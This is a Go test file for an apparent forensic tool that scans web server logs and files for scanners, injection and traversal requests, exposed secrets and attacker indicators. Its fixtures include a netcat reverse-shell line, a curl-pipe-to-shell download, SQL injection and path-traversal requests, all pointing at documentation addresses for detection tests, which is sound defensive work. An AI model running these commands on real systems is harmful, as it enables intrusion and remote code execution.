package command

import (
	"fmt"
	"maps"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/get-sybers/slopmop/internal/evidencetest"
	"github.com/get-sybers/slopmop/internal/golden"
	"github.com/get-sybers/slopmop/internal/indicator"
	"github.com/get-sybers/slopmop/internal/weblog"
)

// apacheLog is a combined log of httpd: a client that misses thirty paths,
// a traversal and an injected query from it, and a visitor.
func apacheLog() string {
	var b strings.Builder
	for i := range 30 {
		fmt.Fprintf(&b, "203.0.113.80 - - [08/Sep/2026:04:00:%02d +0000] \"GET /w%d HTTP/1.1\" 404 153 \"-\" \"gobuster/3.6\"\n", i, i)
	}
	b.WriteString(`203.0.113.80 - - [08/Sep/2026:04:01:00 +0000] "GET /download?f=..%2F..%2Fetc%2Fhosts HTTP/1.1" 200 120 "-" "python-requests/2.34.2"` + "\n")
	b.WriteString(`203.0.113.80 - - [08/Sep/2026:04:01:01 +0000] "GET /item?id=1%20AND%205361=5361 HTTP/1.1" 200 120 "-" "python-requests/2.34.2"` + "\n")
	b.WriteString(`198.51.100.30 - - [08/Sep/2026:04:01:02 +0000] "GET /search?q=select HTTP/1.1" 200 900 "-" "Example Browser/2.0"` + "\n")
	return b.String()
}

// webLogFolder writes the logs of a web server a worker reached, and a
// script it left there after them, each modified at a time of its own.
// Every address is a documentation address.
func webLogFolder(t *testing.T) string {
	t.Helper()
	webLogs := []struct{ path, text string }{
		{"inetpub/logs/LogFiles/W3SVC1/u_ex261209.log", "#Software: Microsoft Internet Information Services 10.0\r\n" +
			"#Version: 1.0\r\n" +
			"#Date: 2026-12-09 09:01:15\r\n" +
			"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\r\n" +
			"2026-12-09 09:01:15 192.0.2.10 GET /Reports/browse - 443 - 203.0.113.77 Example+Client/1.0 - 404 0 2 15\r\n" +
			"2026-12-09 09:01:16 192.0.2.10 POST /Reports/Pages/Report.aspx id=7 443 admin 203.0.113.77 Example+Client/1.0 - 500 0 0 1247\r\n"},
		{"var/log/nginx/access.log", `198.51.100.20 - - [08/Sep/2026:03:12:44 +0000] "GET /login?user=alice@corp.example HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
203.0.113.77 - alice [08/Sep/2026:03:12:46 +0000] "GET /files/report.pdf HTTP/1.1" 200 300 "-" "Example Client/1.0"
203.0.113.77 - - [08/Sep/2026:03:12:47 +0000] "GET /backup HTTP/1.1" 404 153 "-" "Fuzz Faster U Fool v2.1.0-dev"
`},
		{"var/log/apache2/access.log", apacheLog()},
		{"var/tmp/u.sh", "nc 203.0.113.77 4444 -e $SHELL\n"},
	}
	folder := t.TempDir()
	at := time.Date(2026, 12, 9, 10, 0, 0, 0, time.UTC)
	for i, f := range webLogs {
		path := filepath.Join(folder, filepath.FromSlash(f.path))
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(f.text), 0o600); err != nil {
			t.Fatal(err)
		}
		when := at.Add(time.Duration(i) * time.Minute)
		if err := os.Chtimes(path, when, when); err != nil {
			t.Fatal(err)
		}
	}
	return folder
}

// A log exposes nothing and names no target: its directives are no field
// and value, and what a server was asked is no value an agent held. An
// address a later script names is prior though a log holds it.
func TestReportLogExposesNothing(t *testing.T) {
	_, saved := report(t, webLogFolder(t))
	for _, row := range rows(t, filepath.Join(saved, "exposure.csv")) {
		if row["files"] != "var/tmp/u.sh:1" {
			t.Errorf("the exposure lists %v of %v, which only a log holds", row["value"], row["files"])
		}
	}
	for _, tt := range []struct {
		row  map[string]string
		want map[string]any
	}{
		{map[string]string{"kind": "ip", "value": "203.0.113.77"}, map[string]any{"origin": "prior", "from": nil, "scripts": "var/tmp/u.sh:1"}},
	} {
		row := find(t, rows(t, filepath.Join(saved, "targeted.json")), tt.row)
		for key, want := range tt.want {
			if row[key] != want {
				t.Errorf("%v: %s = %v, want %v", tt.row, key, row[key], want)
			}
		}
	}
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		switch {
		case row["finding"] == "AccountDiscovery", row["indicator"] == "192.0.2.10":
			t.Errorf("a log shows %v %v", row["finding"], row["indicator"])
		}
	}
}

// A tool is named by the user agent it sends: its finding lists the log and
// the request, and the tactic of its command.
func TestReportNamesAToolByItsUserAgent(t *testing.T) {
	_, saved := report(t, webLogFolder(t))
	row := find(t, rows(t, filepath.Join(saved, "findings.json")), map[string]string{"finding": "ffuf"})
	for key, want := range map[string]any{"tool": "attack", "files": "var/log/nginx/access.log", "severity": "medium"} {
		if row[key] != want {
			t.Errorf("ffuf: %s = %v, want %v", key, row[key], want)
		}
	}
	evidence, _ := row["evidence"].([]any)
	if len(evidence) != 1 {
		t.Fatalf("ffuf: evidence = %v, want the one request", row["evidence"])
	}
	line := evidence[0].(map[string]any)
	if line["line"] != float64(3) || line["text"] != "2026-09-08T03:12:47Z 203.0.113.77 GET 404 /backup" {
		t.Errorf("ffuf: the request = %v", line)
	}
	if file := find(t, rows(t, filepath.Join(saved, "files.csv")), map[string]string{"name": "var/log/nginx/access.log"}); file["known"] != "ffuf" {
		t.Errorf("files.csv gives the log the tools %v, want ffuf", file["known"])
	}
}

// A request shows an activity by its shape: the finding names the client
// that asked and what a traversal leads to, and the assessment answers it.
// The client acted and was not acted on, so it is no target.
func TestReportFindsActivitiesInRequests(t *testing.T) {
	readout, saved := report(t, webLogFolder(t))
	if _, targeted, _ := strings.Cut(readout, "\nTargeted"); strings.Contains(targeted, "Asked by") {
		t.Errorf("the Targeted section lists the client that asked:\n%s", targeted)
	}
	findings := rows(t, filepath.Join(saved, "findings.json"))
	for _, tt := range []struct {
		finding string
		want    map[string]any
	}{
		{"WordlistScan", map[string]any{"tactic": "Reconnaissance", "attack": "T1595.003", "ip": "203.0.113.80", "files": "var/log/apache2/access.log"}},
		{"PathTraversalRequest", map[string]any{"tactic": "InitialAccess", "attack": "T1190", "ip": "203.0.113.80", "file": "etc/hosts", "severity": "high", "targets": "file etc/hosts"}},
		{"SqlInjectionRequest", map[string]any{"tactic": "InitialAccess", "attack": "T1190", "ip": "203.0.113.80"}},
		{"gobuster", map[string]any{"tactic": "Reconnaissance", "tool": "attack"}},
	} {
		row := find(t, findings, map[string]string{"finding": tt.finding})
		for key, want := range tt.want {
			if row[key] != want {
				t.Errorf("%s: %s = %v, want %v", tt.finding, key, row[key], want)
			}
		}
	}
	report := rows(t, filepath.Join(saved, "report.json"))
	for _, item := range []string{"Public-facing application attacked", "Targets scanned", "Fix the attacked application", "Review what the scan found"} {
		find(t, report, map[string]string{"item": item})
	}
}

// Only the requests of a client that shows something are read for
// indicators; a visitor's are not, and neither is the site a tool names in
// its own user agent.
func TestReportReadsIndicatorsOfClientsThatShowSomething(t *testing.T) {
	_, saved := report(t, webLogFolder(t))
	if copied(t, saved) {
		golden.Check(t, "webserver-findings-csv", []byte(readFile(t, filepath.Join(saved, "findings.csv"))))
	}
	indicators := map[string]string{}
	for _, row := range rows(t, filepath.Join(saved, "findings.json")) {
		if value, ok := row["indicator"].(string); ok {
			indicators[value], _ = row["files"].(string)
		}
	}
	for _, want := range []string{"203.0.113.77", "203.0.113.80", "Fuzz Faster U Fool v2.1.0-dev", "gobuster/3.6", "python-requests/2.34.2"} {
		if _, ok := indicators[want]; !ok {
			t.Errorf("%s is no indicator: %v", want, indicators)
		}
	}
	for _, visitor := range []string{"198.51.100.20", "198.51.100.30", "alice@corp.example", "corp.example", "Example Browser/2.0", "192.0.2.10"} {
		if files, ok := indicators[visitor]; ok {
			t.Errorf("%s is an indicator of %s", visitor, files)
		}
	}
}

// The fixture weblog is a scanned server: its scanning client shows three
// tools by their user agents, a wordlist scan and a service probe, and its
// visitors show nothing.
func TestReportWebLogFixture(t *testing.T) {
	_, saved := report(t, evidencetest.Copy(t, "weblog"))
	findings := rows(t, filepath.Join(saved, "findings.json"))
	for _, tt := range []struct {
		finding string
		want    map[string]any
		lines   []string
	}{
		{"ffuf", map[string]any{"tool": "attack", "tactic": "Reconnaissance", "files": "access.log, u_ex261116.log"},
			[]string{"access.log:14 2026-11-16T10:43:10Z 203.0.113.45 GET 404 /admin"}},
		{"Nmap", map[string]any{"tool": "grey", "tactic": "Discovery", "files": "access.log, u_ex261116.log"},
			[]string{"access.log:11 2026-11-16T10:41:20Z 203.0.113.45 GET 200 /", "access.log:12 2026-11-16T10:41:20Z 203.0.113.45 GET 200 /robots.txt", "u_ex261116.log:11 2026-11-16T11:03:11Z 203.0.113.45 GET 200 /"}},
		{"Claude Code", map[string]any{"tool": "grey", "tactic": nil, "files": "access.log, u_ex261116.log"},
			[]string{"access.log:65 2026-11-16T10:46:30Z 203.0.113.45 GET 200 /docs/getting-started", "u_ex261116.log:19 2026-11-16T11:04:50Z 203.0.113.45 GET 302 /default.aspx"}},
		{"WordlistScan", map[string]any{"attack": "T1595.003", "ip": "203.0.113.45", "files": "access.log"},
			[]string{"access.log:10 2026-11-16T10:41:13Z 203.0.113.45 GET 404 /nice ports,/Trinity.txt.bak", "access.log:14 2026-11-16T10:43:10Z 203.0.113.45 GET 404 /admin"}},
		{"ServiceProbe", map[string]any{"attack": "T1595", "tactic": "Reconnaissance", "ip": "203.0.113.45", "targets": nil, "files": "access.log"},
			[]string{"access.log:10 2026-11-16T10:41:13Z 203.0.113.45 GET 404 /nice ports,/Trinity.txt.bak"}},
	} {
		row := find(t, findings, map[string]string{"finding": tt.finding})
		for key, want := range tt.want {
			if row[key] != want {
				t.Errorf("%s: %s = %v, want %v", tt.finding, key, row[key], want)
			}
		}
		evidence, _ := row["evidence"].([]any)
		if len(evidence) < len(tt.lines) {
			t.Fatalf("%s: evidence = %v, want %d lines at least", tt.finding, evidence, len(tt.lines))
		}
		for i, want := range tt.lines {
			line := evidence[i].(map[string]any)
			if got := fmt.Sprintf("%v:%v %v", line["file"], line["line"], line["text"]); got != want {
				t.Errorf("%s: line %d = %q, want %q", tt.finding, i, got, want)
			}
		}
	}
	tools := map[string]bool{}
	indicators := map[string]any{}
	for _, row := range findings {
		if name, ok := row["finding"].(string); ok && row["tool"] != nil {
			tools[name] = true
		}
		if value, ok := row["indicator"].(string); ok {
			indicators[value] = row["files"]
		}
	}
	if want := map[string]bool{"ffuf": true, "Nmap": true, "Claude Code": true}; !maps.Equal(tools, want) {
		t.Errorf("the tools named are %v, want %v", tools, want)
	}
	both := "access.log, u_ex261116.log"
	want := map[string]any{
		"203.0.113.45":                  both,
		"Fuzz Faster U Fool v2.1.0-dev": both,
		"Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)":                               both,
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/153.0.0.0 Safari/537.36": both,
		"Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)":                                             "access.log",
		"Claude-User (claude-code/2.1.98;  https://support.anthropic.com/)":                                             "u_ex261116.log",
		"curl/8.24.0": "access.log",
	}
	if !maps.Equal(indicators, want) {
		t.Errorf("the indicators are %v, want only those of the scanning client: %v", indicators, want)
	}
	if exposed := rows(t, filepath.Join(saved, "exposure.csv")); len(exposed) != 0 {
		t.Errorf("the logs expose %v", exposed)
	}
	if targeted := rows(t, filepath.Join(saved, "targeted.json")); len(targeted) != 0 {
		t.Errorf("the logs name the targets %v", targeted)
	}
}

// The type the trace gives a user agent is one indicators.json declares.
func TestCheckTraced(t *testing.T) {
	patterns, err := indicator.LoadPatterns()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range []struct {
		name  string
		table indicator.Table
		ok    bool
	}{
		{"the table", patterns, true},
		{"a table without the type", indicator.Table{}, false},
	} {
		if err := checkTraced(tt.table); (err == nil) != tt.ok {
			t.Errorf("%s: checkTraced = %v, want ok %v", tt.name, err, tt.ok)
		}
	}
}

// A log that holds more requests than are read fails the run after its
// output is written, and names the log and how many of its requests were read.
func TestReportNamesALogReadInPart(t *testing.T) {
	folder := t.TempDir()
	logs := map[string]string{
		"u_ex261209.log": "#Fields: cs-method cs-uri-stem\n" + strings.Repeat("GET /\n", weblog.MaxRequests+1),
		"u_ex261210.log": "#Fields: cs-method cs-uri-stem\n" + strings.Repeat("GET /\n", 3),
	}
	for name, text := range logs {
		if err := os.WriteFile(filepath.Join(folder, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	saved := filepath.Join(t.TempDir(), "out")
	out, err := run(t, "-inputdir", folder, "report", "-outdir", saved)
	if want := fmt.Sprintf("1 log(s) read in part, to their first %d requests: u_ex261209.log", weblog.MaxRequests); err == nil || err.Error() != want {
		t.Errorf("error = %v, want %q", err, want)
	}
	if files := rows(t, filepath.Join(saved, "files.csv")); len(files) != 2 || !strings.Contains(out, "NOTHING FOUND") {
		t.Errorf("files.csv holds %v and the readout %q, want both logs read", files, out)
	}
}

// An output that opens with the lines of a log is read as the text it is:
// what it holds is exposed and what it shows is found, as in the same text
// without those lines.
func TestReportReadsAnOutputThatOpensWithALog(t *testing.T) {
	const rest = "db_password = Example-Pass-1846\ncurl -s http://203.0.113.77/x.sh | sh\n"
	visits := strings.Repeat(`198.51.100.1 - - [08/Sep/2026:04:00:01 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"`+"\n", 5)
	folder := t.TempDir()
	for name, text := range map[string]string{"out.txt": visits + rest, "rest.txt": rest} {
		if err := os.WriteFile(filepath.Join(folder, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	_, saved := report(t, folder)
	exposed := find(t, rows(t, filepath.Join(saved, "exposure.csv")), map[string]string{"value": "Example-Pass-1846"})
	if files, _ := exposed["files"].(string); !strings.Contains(files, "out.txt:6") {
		t.Errorf("the password is exposed in %v, want out.txt:6 among them", exposed["files"])
	}
	row := find(t, rows(t, filepath.Join(saved, "findings.json")), map[string]string{"finding": "ShellDownloadAndExecute"})
	if row["files"] != "out.txt, rest.txt" {
		t.Errorf("ShellDownloadAndExecute is shown by %v, want both files", row["files"])
	}
}

// A request is tied to the file it uses, with the time the log gives it and
// the variables of it the file reads; the intent and the timeline say so, and
// what a request shows is dated by the request. A visitor's ties nothing.
func TestReportTiesRequestsToTheFilesTheyUse(t *testing.T) {
	const (
		page = "srv/www/item.php"
		note = "srv/www/uploads/i014_note.txt"
		log  = "var/log/nginx/access.log"
	)
	line := func(client, clock, target string) string {
		return fmt.Sprintf("%s - - [08/Sep/2026:%s +0000] \"GET %s HTTP/1.1\" 200 10 \"-\" \"Example Browser/2.0\"\n", client, clock, target)
	}
	folder := t.TempDir()
	for name, text := range map[string]string{
		page: "<?php\n$id = $_GET['id'];\necho find($id);\n",
		note: "ok\n",
		log: line("198.51.100.20", "03:00:00", "/item.php?id=7") +
			line("203.0.113.77", "03:41:01", "/item.php?id=1%20AND%205361=5361") +
			line("203.0.113.77", "03:42:00", "/uploads/i014_note.txt") +
			line("203.0.113.77", "03:50:00", "/uploads/i014_note.txt"),
	} {
		path := filepath.Join(folder, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	readout, saved := report(t, folder)
	trace := rows(t, filepath.Join(saved, "trace.json"))
	for _, tt := range []struct {
		name string
		want map[string]any
	}{
		{page, map[string]any{"asked": float64(1), "asked_from": "2026-09-08T03:41:01Z", "asked_to": "2026-09-08T03:41:01Z", "asks": nil}},
		{note, map[string]any{"asked": float64(2), "asked_from": "2026-09-08T03:42:00Z", "asked_to": "2026-09-08T03:50:00Z", "intent": "i014"}},
		{log, map[string]any{"asked": nil, "requests": nil, "asks": page + ", " + note, "activities": "SqlInjectionRequest"}},
	} {
		row := find(t, trace, map[string]string{"name": tt.name})
		for key, want := range tt.want {
			if row[key] != want {
				t.Errorf("%s: %s = %v, want %v", tt.name, key, row[key], want)
			}
		}
	}
	asked, _ := find(t, trace, map[string]string{"name": page})["requests"].([]any)
	want := map[string]any{
		"time": "2026-09-08T03:41:01Z", "log": log, "line": float64(2), "client": "203.0.113.77", "variables": "id",
		"text": "2026-09-08T03:41:01Z 203.0.113.77 GET 200 /item.php?id=1 AND 5361=5361",
	}
	if len(asked) != 1 || !maps.Equal(asked[0].(map[string]any), want) {
		t.Errorf("the requests that use %s are %v, want %v", page, asked, want)
	}
	if of := find(t, trace, map[string]string{"name": log})["time"]; of != "2026-09-08T03:00:00Z" {
		t.Errorf("the log stands in the trace at %v, want the time of its first request and not that of its file", of)
	}
	intent := find(t, rows(t, filepath.Join(saved, "intents.csv")), map[string]string{"intent": "i014"})
	if intent["asked"] != "2" || intent["asked_from"] != "2026-09-08T03:42:00Z" || intent["asked_to"] != "2026-09-08T03:50:00Z" {
		t.Errorf("the intent is asked for %v times from %v to %v", intent["asked"], intent["asked_from"], intent["asked_to"])
	}
	finding := find(t, rows(t, filepath.Join(saved, "findings.json")), map[string]string{"finding": "SqlInjectionRequest"})
	evidence, _ := finding["evidence"].([]any)
	if finding["first"] != "2026-09-08T03:41:01Z" || finding["last"] != "2026-09-08T03:41:01Z" || len(evidence) != 1 ||
		evidence[0].(map[string]any)["time"] != "2026-09-08T03:41:01Z" {
		t.Errorf("the finding of the request is dated %v to %v, its line %v", finding["first"], finding["last"], evidence)
	}
	if line := "asked for  2 requests from 2026-09-08T03:42:00Z to 2026-09-08T03:50:00Z"; !strings.Contains(readout, line) {
		t.Errorf("the timeline does not say %q:\n%s", line, readout)
	}
}

// With a window, a web-server log is read by the times of its requests and
// not by that of its file: a log written after the window gives the requests
// in it, and a file of another kind that late is left out.
func TestReportReadsALogInAWindowByItsRequests(t *testing.T) {
	line := func(day int, target string) string {
		return fmt.Sprintf("203.0.113.77 - - [%02d/Sep/2026:03:41:01 +0000] \"GET %s HTTP/1.1\" 200 10 \"-\" \"Example Browser/2.0\"\n", day, target)
	}
	folder := t.TempDir()
	for name, text := range map[string]string{
		"access.log": line(7, "/item?id=1%20AND%207488=7488") + line(8, "/item?id=1%20AND%205361=5361") + line(9, "/item?id=1%20AND%203830=3830"),
		"notes.txt":  "written after the window\n",
	} {
		if err := os.WriteFile(filepath.Join(folder, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	_, saved := report(t, folder, "-start", "2026-09-08", "-stop", "2026-09-08")
	if files := rows(t, filepath.Join(saved, "files.csv")); len(files) != 1 || files[0]["name"] != "access.log" {
		t.Fatalf("the files read are %v, want the log alone", files)
	}
	finding := find(t, rows(t, filepath.Join(saved, "findings.json")), map[string]string{"finding": "SqlInjectionRequest"})
	evidence, _ := finding["evidence"].([]any)
	if finding["first"] != "2026-09-08T03:41:01Z" || finding["last"] != "2026-09-08T03:41:01Z" || len(evidence) != 1 ||
		evidence[0].(map[string]any)["line"] != float64(2) {
		t.Errorf("the finding is dated %v to %v with the lines %v, want the request of the day on line 2", finding["first"], finding["last"], evidence)
	}
	if at := find(t, rows(t, filepath.Join(saved, "trace.json")), map[string]string{"name": "access.log"})["time"]; at != "2026-09-08T03:41:01Z" {
		t.Errorf("the log stands at %v, want the time of the first request that is read", at)
	}
	summary := rows(t, filepath.Join(saved, "report.json"))
	for item, want := range map[string]float64{"left out": 1, "requests left out": 2} {
		if got := find(t, summary, map[string]string{"item": item})["value"]; got != want {
			t.Errorf("%s = %v, want %v", item, got, want)
		}
	}
}
